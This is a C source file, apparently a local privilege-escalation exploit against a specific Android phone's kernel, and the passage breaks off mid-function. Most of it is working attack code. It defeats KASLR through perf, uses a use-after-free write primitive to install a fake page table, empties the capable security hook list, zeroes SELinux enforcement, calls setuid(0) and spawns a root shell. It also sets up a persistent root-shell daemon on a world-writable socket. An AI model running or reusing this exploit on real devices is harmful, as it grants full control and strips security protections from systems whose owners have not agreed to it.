/* SPDX-License-Identifier: AGPL-3.0-only */
/* rootchain.c (slim) — rootloop 所需的最少代码
 * 保留：perf KASLR slide、fake-PGD 安装链、setuid 验证、rootloop 编排。
 * 历史探测/实验模式已归档到 archive/20251128-cleanup-src-full.tar.gz。
 */
#include "common.h"
#include <stdarg.h>
#include <sys/utsname.h>
#include <sys/mount.h>
#include <sys/un.h>
#include <poll.h>
#include <termios.h>
#include "rootd_proto.h"

/* 链安装用到的静态地址常量 */
#define IMG_PHYS_BASE2        P0_KERNEL_PHYS_LOAD /* Y75: boot.img kernel_addr */
#define STATIC_TEXT_BASE2     KIMAGE_TEXT_BASE /* Y75 _text */

/* slide.c 需要（原定义在 fops.c） */
void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}


int kaslr_done;
int kaslr_step;
uint64_t kaslr_base;
uint64_t kaslr_slide;

/* Gate 7 crash diagnosis: durable fsynced trace in /data/local/tmp. */
static int g7_trace_fd = -1;
int y75_g7_trace_enabled(void) { return g7_trace_fd >= 0; }
void y75_g7_trace(const char *fmt, ...) {
  if (g7_trace_fd < 0) return;
  char buf[256];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);
  if (n <= 0) return;
  if (n >= (int)sizeof(buf)) n = (int)sizeof(buf) - 1;
  ssize_t w = write(g7_trace_fd, buf, (size_t)n);
  (void)w;
  fsync(g7_trace_fd);
}

/* Y75_CHAIN_RETRY=n: a chain that reports failure (no completed write) is
 * retried up to n more times. Each try is a fresh fork, so it gets fresh futex
 * words and waiter threads - a new lane. A try that returns success is not
 * retried, so the default (0) behavior is unchanged. Note the success signal
 * is sched_setattr returning 0 quickly, not a readback of the write. */
static int chain_retry_count(void) {
  const char *v = getenv("Y75_CHAIN_RETRY");
  if (!v || !v[0]) return 0;
  int n = atoi(v);
  if (n < 0) n = 0;
  if (n > 3) n = 3;
  return n;
}

/* 对 mm M 安装 fake PGD：*(M+MM_PGD_OFF) = base + PGD_PAGE_KERNEL_OFF */
static int chain_install_pgd_delay(uintptr_t base, uintptr_t M, int delay_usec) {
  page_base = base;
  fake_lock = base;
  slide_write_target = M + MM_PGD_OFF;
  slide_write_value = base + PGD_PAGE_KERNEL_OFF;
  slide_write_active = 1;
  slide_route_delay_usec = delay_usec;
  int tries = 1 + chain_retry_count();
  int st = 0;
  for (int t = 0; t < tries; t++) {
    pid_t w = SYSCHK(fork());
    if (w == 0) {
      uint64_t ok = slide_write_test_run();
      y75_g7_trace("chain child: try=%d ok=%llu active=%d target=%016zx value=%016zx\n",
                   t, (unsigned long long)ok, slide_write_active,
                   slide_write_target, slide_write_value);
      _exit(ok ? 0 : 1);
    }
    y75_g7_trace("chain parent: try=%d forked=%d target=%016zx value=%016zx\n",
                 t, (int)w, slide_write_target, slide_write_value);
    st = 0;
    SYSCHK(waitpid(w, &st, 0));
    if (WIFEXITED(st) && WEXITSTATUS(st) == 0) break;
  }
  return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}


/* Clean 8-byte zero write with the same UAF primitive. With value=0 the
 * rb_erase promotes a NULL child, so rb_set_parent() is not executed and the
 * `*(value) = pc` side store of the pointer-write shape does not happen. */
static int chain_zero_write_delay(uintptr_t base, uintptr_t target, int delay_usec) {
  page_base = base;
  fake_lock = base;
  slide_write_target = target;
  slide_write_value = 0;
  slide_write_active = 1;
  slide_route_delay_usec = delay_usec;
  int tries = 1 + chain_retry_count();
  int st = 0;
  for (int t = 0; t < tries; t++) {
    pid_t w = SYSCHK(fork());
    if (w == 0) {
      uint64_t ok = slide_write_test_run();
      y75_g7_trace("zero child: try=%d ok=%llu target=%016zx\n",
                   t, (unsigned long long)ok, slide_write_target);
      _exit(ok ? 0 : 1);
    }
    st = 0;
    SYSCHK(waitpid(w, &st, 0));
    if (WIFEXITED(st) && WEXITSTATUS(st) == 0) break;
  }
  return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

static void cs_mark(const char *s);
static void root_console(void);
static int cs_trace;

/* Generic constrained write. Forward shape writes `value` to `target` and
 * clobbers *(value). Reverse shape keeps the written pointer's first qword
 * intact and clobbers *(value+8) instead. No PGD is installed. */
int chain_write_delay(uintptr_t base, uintptr_t target, uintptr_t value,
                      int reverse, int delay_us);
int chain_write_delay(uintptr_t base, uintptr_t target, uintptr_t value,
                             int reverse, int delay_usec) {
  if (cs_trace) {
    char b[96];
    snprintf(b, sizeof b, "CW:start t=%016zx v=%016zx rev=%d\n",
             (size_t)target, (size_t)value, reverse);
    cs_mark(b);
  }
  page_base = base;
  fake_lock = base;
  slide_write_target = target;
  slide_write_value = value;
  slide_write_reverse = reverse;
  slide_write_active = 1;
  slide_route_delay_usec = delay_usec;
  int tries = 1 + chain_retry_count();
  int st = 0;
  for (int t = 0; t < tries; t++) {
    pid_t w = SYSCHK(fork());
    if (w == 0) {
      uint64_t ok = slide_write_test_run();
      _exit(ok ? 0 : 1);
    }
    st = 0;
    SYSCHK(waitpid(w, &st, 0));
    if (cs_trace) {
      char b[64];
      snprintf(b, sizeof b, "CW:try%d status=%08x\n", t, st);
      cs_mark(b);
    }
    if (WIFEXITED(st) && WEXITSTATUS(st) == 0) break;
  }
  if (cs_trace) {
    char b[64];
    snprintf(b, sizeof b, "CW:done status=%08x\n", st);
    cs_mark(b);
  }
  slide_write_reverse = 0;
  return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

/* Repair the entries the pointer-write shape clobbers in a fake PGD page:
 * entry0 gets pc (= M+0x40) and entry3 gets the payload base. */
static void chain_repair_pgd(uintptr_t pgd_kva) {
  static const size_t bad[] = { 0, 3 };
  for (size_t i = 0; i < sizeof(bad)/sizeof(bad[0]); i++) {
    uintptr_t rp = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (!rp) { pr_warning("rootloop: repair prepare failed entry=%zu\n", bad[i]); continue; }
    int rc = chain_zero_write_delay(rp, pgd_kva + bad[i] * 8, 50000);
    pr_info("rootloop: zero entry=%zu code=%d\n", bad[i], rc);
  }
}

/* Post-root hardening before the PGD repair window: compaction must not
 * migrate the fake mm's pages, and the fake-PGD processes must not run or be
 * reclaimed while the poisoned entries are being replaced. */
static void rootloop_sysctl_zero(const char *path) {
  int fd = open(path, O_WRONLY);
  if (fd < 0) return;
  ssize_t r = write(fd, "0", 1); (void)r;
  close(fd);
}

static void rootloop_harden(pid_t worker_pid) {
  rootloop_sysctl_zero("/proc/sys/vm/compact_unevictable_allowed");
  rootloop_sysctl_zero("/proc/sys/kernel/panic_on_oops");
  rootloop_sysctl_zero("/proc/sys/kernel/panic_on_warn");
  rootloop_sysctl_zero("/proc/sys/vm/swappiness");
  DIR *d = opendir("/proc");
  if (!d) return;
  struct dirent *de;
  while ((de = readdir(d))) {
    int pid = atoi(de->d_name);
    if (pid <= 1 || pid == (int)getpid() || pid == (int)worker_pid) continue;
    char path[64], comm[32] = {0};
    snprintf(path, sizeof(path), "/proc/%d/comm", pid);
    int fd = open(path, O_RDONLY);
    if (fd < 0) continue;
    ssize_t n = read(fd, comm, sizeof(comm) - 1);
    close(fd);
    if (n <= 0) continue;
    comm[strcspn(comm, "\n")] = 0;
    if (strcmp(comm, "y75_full") != 0) continue;
    kill(pid, SIGSTOP);
    snprintf(path, sizeof(path), "/proc/%d/oom_score_adj", pid);
    fd = open(path, O_WRONLY);
    if (fd >= 0) { ssize_t r = write(fd, "-1000", 5); (void)r; close(fd); }
    pr_info("rootloop: stopped agent pid=%d\n", pid);
  }
  closedir(d);
}

static int dr_try_root(const char *tag) {
  errno = 0;
  long r = syscall(SYS_setuid, 0);
  int e = errno;
  pr_info("dataroot: [%s] setuid(0) ret=%ld errno=%d uid=%d euid=%d\n",
          tag, r, e, (int)getuid(), (int)geteuid());
  if (r == 0 || getuid() == 0) {
    syscall(SYS_setgid, 0);
    return 0;
  }
  return -1;
}

/* ===== rootloop：worker 隔离多 attempt + capable/SELinux 双写 + 稳定 root shell =====
 * 每次 attempt 在独立 worker 中做 prepare(SLIDE) + 一次链安装 fake PGD +
 * agent 拷贝（16B capable 自指 + 1B enforcing=0）。miss 时 worker 退出回收，安全重试。
 * 命中后父进程 setuid(0) 进入 root shell；worker 常驻持有 agent/reclaim fd，
 * 保证 fake PGD 页不被释放。fake PGD 只映射 block1，rmap 遍历安全，设备不崩。 */
static uintptr_t rootloop_slide = 0;

static int rootloop_attempt_child(int wfd, int go_fd) {
  uintptr_t cap_va = SECURITY_HOOK_CAPABLE_HEAD + rootloop_slide;
  uint8_t cap_patch[16];
  memcpy(cap_patch, &cap_va, 8);
  memcpy(cap_patch + 8, &cap_va, 8);
  uint64_t cap_phys = IMG_PHYS_BASE2 +
      (SECURITY_HOOK_CAPABLE_HEAD - STATIC_TEXT_BASE2);
  uint64_t enf_phys = IMG_PHYS_BASE2 + SELINUX_ENFORCING_OFF;
  uintptr_t base = prepare_controlled_page(PAGE_PAYLOAD_SLIDE);
  if (!base) return 1;
  int s1 = -1, s2 = -1;
  pid_t ag = -1;
  uintptr_t M = spawn_dual_write_agent_and_leak(&s1, &s2,
      (uintptr_t)cap_phys, 16, (uintptr_t)enf_phys, 1, &ag);
  if (M == (uintptr_t)-1 || s1 < 0 || s2 < 0) return 1;
  int code = chain_install_pgd_delay(base, M, 50000);
  pr_info("rootloop: chain code=%d\n", code);
  if (code != 0) {
    close(s1); close(s2);
    kill(ag, SIGKILL); waitpid(ag, NULL, 0);
    return 1;
  }
  uint8_t buf[17];
  memcpy(buf, cap_patch, 16);
  buf[16] = 0;                 /* enforcing = 0 */
  ssize_t w = send(s1, buf, sizeof(buf), 0);
  usleep(300000);
  int alive = (waitpid(ag, NULL, WNOHANG) == 0);
  pr_success("rootloop: send=%zd agent_alive=%d\n", w, alive);
  if (!alive) { close(s1); close(s2); return 1; }
  /* Phase 1 done. The parent now has root and hardens the system (compaction
   * off, fake-PGD processes stopped) before we neutralize the poisoned PGD. */
  unsigned char out[9];
  out[0] = 'S';
  memcpy(out + 1, &M, 8);
  ssize_t x = write(wfd, out, sizeof(out)); (void)x;
  close(wfd);
  char go = 0;
  ssize_t gr = read_timeout_ms(go_fd, &go, 1, 600000);
  close(go_fd);
  const char *rp = getenv("EXPLOIT_REPAIR");
  int repair = (rp && atoi(rp) != 0);
  if (gr == 1 && go == 'G' && repair) {
    /* Empty valid PGD: none entries are safe for every kernel walk. */
    uintptr_t conv = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (conv) {
      int ccode = chain_install_pgd_delay(conv, M, 50000);
      pr_info("rootloop: convert code=%d base=%016zx\n", ccode, conv);
      if (ccode == 0) chain_repair_pgd(conv + PGD_PAGE_KERNEL_OFF);
    } else {
      pr_warning("rootloop: convert prepare failed\n");
    }
  } else {
    pr_info("rootloop: repair skipped (r=%zd go=%d repair=%d), PGD left as-is\n",
            gr, (int)go, repair);
  }
  /* 脱离 adb 会话：重定向 stdio，避免持有 pty 导致 adb shell 不退出 */
  int dn = open("/dev/null", O_RDWR);
  if (dn >= 0) { dup2(dn, 0); dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }
  for (;;) pause();
}

int rootloop_run(void) {
  uint64_t slide64 = 0;
  if (y75_perf_slide(&slide64) != 0) { pr_error("rootloop: slide failed\n"); return 1; }
  uintptr_t slide = (uintptr_t)slide64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + slide;
  kaslr_slide = slide;
  rootloop_slide = slide;
  pr_success("rootloop: SLIDE=%016zx\n", slide);
  int maxatt = 8;
  const char *ea = getenv("EXPLOIT_ROOT_ATTEMPTS");
  if (ea && atoi(ea) > 0) maxatt = atoi(ea);
  int hit = 0;
  int go_fd = -1;
  pid_t hit_worker = -1;
  for (int att = 1; att <= maxatt; att++) {
    pr_info("rootloop: attempt %d/%d\n", att, maxatt);
    int pf[2], go[2];
    if (pipe(pf) != 0) break;
    if (pipe(go) != 0) { close(pf[0]); close(pf[1]); break; }
    pid_t w = fork();
    if (w == 0) {
      close(pf[0]);
      close(go[1]);
      setsid();
      signal(SIGHUP, SIG_IGN);
      signal(SIGTERM, SIG_IGN);
      signal(SIGINT, SIG_IGN);
      signal(SIGPIPE, SIG_IGN);
      int rc = rootloop_attempt_child(pf[1], go[0]);
      _exit(rc);
    }
    close(pf[1]);
    close(go[0]);
    unsigned char rb[9] = {0};
    size_t g = 0;
    while (g < sizeof(rb)) {
      ssize_t r = read_timeout_ms(pf[0], rb + g, sizeof(rb) - g, 120000);
      if (r <= 0) break;
      g += (size_t)r;
    }
    close(pf[0]);
    if (g == sizeof(rb) && rb[0] == 'S') {
      hit = 1;
      hit_worker = w;
      go_fd = go[1];
      pr_success("rootloop: HIT attempt=%d (worker lingering)\n", att);
      break;
    }
    close(go[1]);
    pr_info("rootloop: attempt %d missed (safe), retry\n", att);
    kill(w, SIGKILL);
    waitpid(w, NULL, 0);
    usleep(200000);
  }
  if (!hit) { pr_warning("rootloop: all attempts missed this boot\n"); return 1; }
  int rooted = 0;
  for (int t = 0; t < 20; t++) { usleep(150000); if (dr_try_root("rootloop") == 0) { rooted = 1; break; } }
  if (!rooted) { pr_warning("rootloop: root not achieved\n"); return 1; }
  /* Root is ours: protect the repair window before letting the worker
   * neutralize the poisoned PGD. */
  rootloop_harden(hit_worker);
  if (go_fd >= 0) {
    char G = 'G';
    ssize_t gw = write(go_fd, &G, 1); (void)gw;
    close(go_fd);
  }
  char eb[8] = {0};
  int rfd = open("/sys/fs/selinux/enforce", O_RDONLY);
  if (rfd >= 0) { ssize_t rn = read(rfd, eb, 7); close(rfd); (void)rn; }
  pr_success("rootloop: ROOT OK uid=%d euid=%d selinux='%s'\n",
             (int)getuid(), (int)geteuid(), eb);
  /* 降低回收压力 */
  {
    int sw = open("/proc/sys/vm/swappiness", O_WRONLY);
    if (sw >= 0) { ssize_t wr = write(sw, "0", 1); (void)wr; close(sw); }
  }
  {
    int pfd = open("/data/local/tmp/root_proof", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (pfd >= 0) {
      char pb[192];
      int pn = snprintf(pb, sizeof(pb), "uid=%d euid=%d gid=%d pid=%d selinux=%s rootloop=1\n",
                        (int)getuid(), (int)geteuid(), (int)getgid(), (int)getpid(), eb);
      ssize_t pw = write(pfd, pb, (size_t)pn); (void)pw;
      close(pfd);
    }
  }
  /* Policy-gate/ksu-domain injection dropped: no Y75 derivation for the
   * PD2156 gate address, and uid 0 + SELinux permissive is sufficient for
   * temporary root. */
  pr_success("rootloop: staying in current domain (uid=0 + SELinux permissive)\n");
  pr_success("rootloop: entering root shell (device should stay until reboot)\n");
  char *argv[] = { "/system/bin/sh", "-i", NULL };
  extern char **environ;
  execve("/system/bin/sh", argv, environ);
  pr_warning("rootloop: execve sh failed errno=%d, lingering\n", errno);
  for (;;) sleep(3600);
}

/* Direct escalation: two constrained writes and nothing else.
 * 1) reverse shape {pc=head, right=head} -> head.next = head.prev = head,
 *    emptying the capable hook list (16 bytes, no fake PGD).
 * 2) forward zero shape at selinux_state -> enforcing=0 and initialized=0
 *    (allow-all), with no side store because the promoted child is NULL. */
int direct_escalation_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("direct: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("direct: SLIDE=%016zx\n", sl);

  uintptr_t hook = SECURITY_HOOK_CAPABLE_HEAD + sl;
  uintptr_t b1 = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  int rc1 = b1 ? chain_write_delay(b1, hook, hook, 1, 50000) : -1;
  pr_info("direct: capable head self-write code=%d head=%016zx\n", rc1, hook);

  uintptr_t sel = SELINUX_STATE + sl;
  uintptr_t b2 = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  int rc2 = b2 ? chain_write_delay(b2, sel, 0, 0, 50000) : -1;
  pr_info("direct: selinux_state zero code=%d va=%016zx\n", rc2, sel);

  int rooted = 0;
  for (int t = 0; t < 20; t++) {
    usleep(150000);
    if (dr_try_root("direct") == 0) { rooted = 1; break; }
  }
  char eb[8] = {0};
  int rfd = open("/sys/fs/selinux/enforce", O_RDONLY);
  if (rfd >= 0) { ssize_t rn = read(rfd, eb, 7); close(rfd); (void)rn; }
  pr_success("direct: rooted=%d uid=%d euid=%d selinux='%s'\n",
             rooted, (int)getuid(), (int)geteuid(), eb);
  if (!rooted) return 1;
  {
    int pfd = open("/data/local/tmp/root_proof", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (pfd >= 0) {
      char pb[192];
      int pn = snprintf(pb, sizeof(pb),
                        "uid=%d euid=%d gid=%d pid=%d selinux=%s direct=1\n",
                        (int)getuid(), (int)geteuid(), (int)getgid(),
                        (int)getpid(), eb);
      ssize_t pw = write(pfd, pb, (size_t)pn); (void)pw;
      close(pfd);
    }
  }
  pr_success("direct: entering root shell\n");
  char *argv[] = { "/system/bin/sh", "-i", NULL };
  extern char **environ;
  execve("/system/bin/sh", argv, environ);
  return 1;
}

/* Page-cred escalation: leak the current task via perf, then point both cred
 * pointers at a fully formed fake cred and repair the side-store clobber.
 * No fake PGD is installed. */
static void cs_mark(const char *s) {
  ssize_t r = write(2, s, strlen(s)); (void)r;
}

/* Durable state marker: works even when stdio fds are gone. */
static void cs_file(const char *s) {
  int fd = open("/data/local/tmp/credstate.txt",
                O_CREAT | O_WRONLY | O_APPEND, 0644);
  if (fd < 0) return;
  ssize_t r = write(fd, s, strlen(s)); (void)r;
  close(fd);
}

/* Durable evidence for the permissive_map restore step (shell-owned file). */
static void cs_rlog(const char *s) {
  int fd = open("/data/local/tmp/restore_fix.log",
                O_CREAT | O_WRONLY | O_APPEND, 0644);
  if (fd < 0) return;
  ssize_t r = write(fd, s, strlen(s)); (void)r;
  close(fd);
}

static void cs_state(const char *tag) {
  char b[160];
  snprintf(b, sizeof(b), "%s uid=%d euid=%d f0=%d f1=%d f2=%d\n", tag,
           (int)getuid(), (int)geteuid(),
           fcntl(0, F_GETFD), fcntl(1, F_GETFD), fcntl(2, F_GETFD));
  cs_file(b);
}

/* Identify fd 0 so a lost stdin is visible in the log. */
static void cs_fd0(const char *tag) {
  char p[128] = {0};
  ssize_t n = readlink("/proc/self/fd/0", p, sizeof(p) - 1);
  char b[192];
  snprintf(b, sizeof(b), "CS:%s fd0=%s (n=%zd)\n", tag, n > 0 ? p : "?", n);
  cs_mark(b);
}

static void cs_sig(int sig, siginfo_t *si, void *uc) {
  (void)uc;
  char b[96];
  int n = snprintf(b, sizeof b, "CS:signal %d addr=%p\n", sig,
                   si ? si->si_addr : (void *)0);
  ssize_t r = write(2, b, (size_t)n); (void)r;
  _exit(0);
}

#define ROOTD_SOCK "/data/local/tmp/rootd.sock"
#define ROOTD_ALLOW "/data/local/tmp/allowed_uids"
#define ROOTD_POLICY "/data/local/tmp/su_policy"

/* Peer auth: uid 0 (root) and 2000 (shell/Shizuku) always. With a policy
 * file (root-only, see rp_policy_check) an explicit uid entry wins and
 * anything else is denied. Without a policy, fall back to the legacy
 * ROOTD_ALLOW list. */
static int rootd_uid_ok(uid_t uid) {
  int r = rp_policy_check(ROOTD_POLICY, uid);
  if (r >= 0) return r;
  if (uid == 0 || uid == 2000) return 1;
  FILE *f = fopen(ROOTD_ALLOW, "r");
  if (!f) return 0;
  char line[64];
  int ok = 0;
  while (fgets(line, sizeof line, f)) {
    if ((uid_t)strtoul(line, NULL, 10) == uid) { ok = 1; break; }
  }
  fclose(f);
  return ok;
}

/* Run shell on the client socket. shell_dom=1 uses runcon so binder calls
 * and properties work (uid stays 0 while SELinux is permissive). */
static void rootd_exec(int shell_dom, char *cmd) {
  extern char **environ;
  char *argv[6];
  int i = 0;
  if (shell_dom) {
    argv[i++] = "/system/bin/runcon";
    argv[i++] = "u:r:shell:s0";
    argv[i++] = "/system/bin/sh";
  } else {
    argv[i++] = "/system/bin/sh";
  }
  if (cmd) { argv[i++] = "-c"; argv[i++] = cmd; }
  else argv[i++] = "-i";
  argv[i] = NULL;
  signal(SIGPIPE, SIG_DFL);
  execve(argv[0], argv, environ);
  _exit(127);
}

/* Clear helper-gone errors for both rootshell and su clients. */
static int rootd_connect(void) {
  int s = socket(AF_UNIX, SOCK_STREAM, 0);
  if (s < 0) { fprintf(stderr, "su: socket failed (errno=%d)\n", errno); return -1; }
  struct sockaddr_un sa;
  memset(&sa, 0, sizeof(sa));
  sa.sun_family = AF_UNIX;
  strncpy(sa.sun_path, ROOTD_SOCK, sizeof(sa.sun_path) - 1);
  if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
    int e = errno;
    if (e == ENOENT)
      fprintf(stderr, "su: no root helper running - in Termux run: root (one attempt per boot)\n");
    else if (e == ECONNREFUSED || e == EACCES) {
      if (rp_attempt_used_this_boot())
        fprintf(stderr, "su: root helper gone - reboot the phone before trying root again\n");
      else
        fprintf(stderr, "su: no root helper running - in Termux run: root (one attempt per boot)\n");
    } else
      fprintf(stderr, "su: connect helper failed (errno=%d)\n", e);
    close(s);
    return -1;
  }
  return s;
}

static int rootd_write_all(int fd, const char *b, ssize_t n) {
  return rp_write_all(fd, b, (size_t)n);
}

/* Framed one-shot helper side: run sh -c, stream stdout/stderr as frames,
 * then terminator frame + exit status. */
static int rootd_wait_status(pid_t pid) {
  int st = 0;
  while (waitpid(pid, &st, 0) < 0) {
    if (errno != EINTR) return 1;
  }
  if (WIFEXITED(st)) return WEXITSTATUS(st);
  if (WIFSIGNALED(st)) return 128 + WTERMSIG(st);
  return 1;
}

static void rootd_framed(int shell_dom, const char *cmd) {
  int pfd[2];
  if (pipe(pfd) != 0) {
    const char *m = "su: pipe failed\n";
    rp_write_all(1, m, strlen(m));
    _exit(1);
  }
  pid_t pid = fork();
  if (pid < 0) {
    const char *m = "su: fork failed\n";
    rp_write_all(1, m, strlen(m));
    _exit(1);
  }
  if (pid == 0) {
    close(pfd[0]);
    int dn = open("/dev/null", O_RDONLY);
    if (dn >= 0) { dup2(dn, 0); if (dn > 0) close(dn); }
    dup2(pfd[1], 1);
    dup2(pfd[1], 2);
    if (pfd[1] > 2) close(pfd[1]);
    rootd_exec(shell_dom, (char *)cmd);
  }
  close(pfd[1]);
  char buf[8192];
  for (;;) {
    ssize_t n = read(pfd[0], buf, sizeof buf);
    if (n > 0) {
      if (rp_send_frame(1, buf, (uint32_t)n) != 0) break;
    } else if (n < 0 && errno == EINTR) {
      continue;
    } else {
      break;
    }
  }
  close(pfd[0]);
  int code = rootd_wait_status(pid);
  rp_send_status(1, code);
  _exit(0);
}

static void rootd_pty_error(const char *what, int e) {
  char b[160];
  int n = snprintf(b, sizeof b, "su: %s failed (errno=%d)\n", what, e);
  if (n > 0) rp_write_all(1, b, (size_t)n);
  _exit(1);
}

/* Interactive helper side: own a pty master/slave pair and relay the client
 * socket to the master. shortcut: initial TIOCSWINSZ only; add SIGWINCH
 * relay if dynamic resize is needed. */
#ifndef TIOCGPTN
#define TIOCGPTN 0x80045430
#endif
#ifndef TIOCSPTLCK
#define TIOCSPTLCK 0x40045431
#endif
static void rootd_pty(int shell_dom, int rows, int cols) {
  int master = open("/dev/ptmx", O_RDWR | O_NOCTTY | O_CLOEXEC);
  if (master < 0) rootd_pty_error("open /dev/ptmx", errno);
  int unlock = 0;
  if (ioctl(master, TIOCSPTLCK, &unlock) != 0)
    rootd_pty_error("TIOCSPTLCK", errno);
  int ptn = -1;
  if (ioctl(master, TIOCGPTN, &ptn) != 0)
    rootd_pty_error("TIOCGPTN", errno);
  char spath[64];
  snprintf(spath, sizeof spath, "/dev/pts/%d", ptn);
  int slave = open(spath, O_RDWR | O_NOCTTY | O_CLOEXEC);
  if (slave < 0) rootd_pty_error("open pty slave", errno);
  struct winsize ws;
  memset(&ws, 0, sizeof ws);
  ws.ws_row = (unsigned short)rows;
  ws.ws_col = (unsigned short)cols;
  ioctl(master, TIOCSWINSZ, &ws);
  pid_t child = fork();
  if (child < 0) { close(slave); close(master); rootd_pty_error("fork", errno); }
  if (child == 0) {
    close(master);
    setsid();
    ioctl(slave, TIOCSCTTY, 0);
    dup2(slave, 0);
    dup2(slave, 1);
    dup2(slave, 2);
    if (slave > 2) close(slave);
    rootd_exec(shell_dom, NULL);
  }
  close(slave);
  int in_open = 1;
  for (;;) {
    struct pollfd pf[2];
    pf[0].fd = master; pf[0].events = POLLIN; pf[0].revents = 0;
    pf[1].fd = in_open ? 0 : -1; pf[1].events = POLLIN; pf[1].revents = 0;
    int pr = poll(pf, 2, -1);
    if (pr < 0) {
      if (errno == EINTR) continue;
      break;
    }
    if (in_open && (pf[1].revents & (POLLIN | POLLHUP | POLLERR))) {
      char b[4096];
      ssize_t n = read(0, b, sizeof b);
      if (n > 0) {
        if (rp_write_all(master, b, (size_t)n) != 0) break;
      } else if (n == 0 || (n < 0 && errno != EINTR)) {
        in_open = 0;
        char eof = (char)VEOF;
        ssize_t w = write(master, &eof, 1); (void)w;
      }
    }
    if (pf[0].revents & (POLLIN | POLLHUP | POLLERR)) {
      char b[4096];
      ssize_t n = read(master, b, sizeof b);
      if (n > 0) {
        if (rp_write_all(1, b, (size_t)n) != 0) break;
      } else if (n < 0 && errno == EINTR) {
        continue;
      } else {
        break;
      }
    }
  }
  kill(-child, SIGHUP);
  kill(child, SIGHUP);
  int st = 0;
  while (waitpid(child, &st, 0) < 0 && errno == EINTR) {}
  close(master);
  _exit(0);
}

static void rootd_write_oom(const char *path) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t r = write(fd, "-1000", 5); (void)r;
    close(fd);
  }
}

/* Keep the helper and the y75_full pinning processes out of the OOM killer. */
static void rootd_protect(void) {
  signal(SIGPIPE, SIG_IGN);
  rootd_write_oom("/proc/self/oom_score_adj");
  DIR *d = opendir("/proc");
  if (!d) return;
  struct dirent *de;
  while ((de = readdir(d))) {
    int pid = atoi(de->d_name);
    if (pid <= 1) continue;
    char cpath[64], comm[32] = {0};
    snprintf(cpath, sizeof cpath, "/proc/%d/comm", pid);
    int fd = open(cpath, O_RDONLY | O_CLOEXEC);
    if (fd < 0) continue;
    ssize_t n = read(fd, comm, sizeof(comm) - 1);
    close(fd);
    if (n <= 0) continue;
    comm[strcspn(comm, "\n")] = 0;
    if (strcmp(comm, "y75_full") != 0) continue;
    char opath[64];
    snprintf(opath, sizeof opath, "/proc/%d/oom_score_adj", pid);
    rootd_write_oom(opath);
  }
  closedir(d);
}

static void rootd_write_marker(void) {
  char boot[80] = {0};
  int bf = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (bf >= 0) {
    ssize_t r = read(bf, boot, sizeof(boot) - 1); (void)r;
    close(bf);
    char *nl = strchr(boot, '\n');
    if (nl) *nl = 0;
  }
  int mf = open("/data/local/tmp/root_ok", O_WRONLY | O_CREAT | O_TRUNC, 0644);
  if (mf >= 0) {
    char pb[192];
    int pn = snprintf(pb, sizeof(pb), "boot_id=%s\nuid=%d euid=%d helper=1\n",
                      boot, (int)getuid(), (int)geteuid());
    ssize_t ww = write(mf, pb, (size_t)pn); (void)ww;
    fchmod(mf, 0644);
    close(mf);
  }
}

/* Reusable full-cap root helper: serve root shells/commands on a unix socket
 * until reboot. Runs inside the grafted anchor, which must never exit. */
static void rootd_serve(void) {
  /* Detach from the launching rish/adb session before binding the socket;
   * session teardown sends SIGHUP, whose default action kills the helper. */
  setsid();
  signal(SIGHUP, SIG_IGN);
  signal(SIGTERM, SIG_IGN);
  signal(SIGINT, SIG_IGN);
  signal(SIGQUIT, SIG_IGN);
  signal(SIGPIPE, SIG_IGN);
  /* Detach stdio first: the launching adb/rish pipe must not hang on failure. */
  int dn = open("/dev/null", O_RDWR);
  if (dn >= 0) { dup2(dn, 0); dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }
  rootd_protect();
  int s = socket(AF_UNIX, SOCK_STREAM, 0);
  struct sockaddr_un sa;
  memset(&sa, 0, sizeof(sa));
  sa.sun_family = AF_UNIX;
  strncpy(sa.sun_path, ROOTD_SOCK, sizeof(sa.sun_path) - 1);
  unlink(ROOTD_SOCK);
  if (s < 0 || bind(s, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
    cs_mark("CS:helper-bind-failed\n");
    for (;;) sleep(300);
  }
  chmod(ROOTD_SOCK, 0666);
  /* Marker before listen: once credswap sees connect succeed, it exists. */
  rootd_write_marker();
  if (listen(s, 16) != 0) {
    cs_mark("CS:helper-listen-failed\n");
    for (;;) sleep(300);
  }
  cs_mark("CS:helper-ready\n");
  for (;;) {
    int c = accept(s, NULL, NULL);
    if (c < 0) { usleep(100000); continue; }
    struct ucred cr;
    socklen_t cl = sizeof(cr);
    if (getsockopt(c, SOL_SOCKET, SO_PEERCRED, &cr, &cl) == 0 &&
        !rootd_uid_ok(cr.uid)) {
      const char *d = "su: uid not allowed\n";
      ssize_t w = write(c, d, strlen(d)); (void)w;
      close(c);
      continue;
    }
    pid_t p = fork();
    if (p == 0) {
      dup2(c, 0); dup2(c, 1); dup2(c, 2);
      if (c > 2) close(c);
      close(s);
      /* Request: "I"/"H" optionally followed by " <rows> <cols>" (pty shell),
       * old raw "C <cmd>"/"X <cmd>", or framed "c <cmd>"/"x <cmd>". */
      char req[4096];
      int rl = 0, complete = 0;
      while (rl < (int)sizeof(req) - 1) {
        char ch;
        ssize_t n = read(0, &ch, 1);
        if (n != 1) _exit(0);
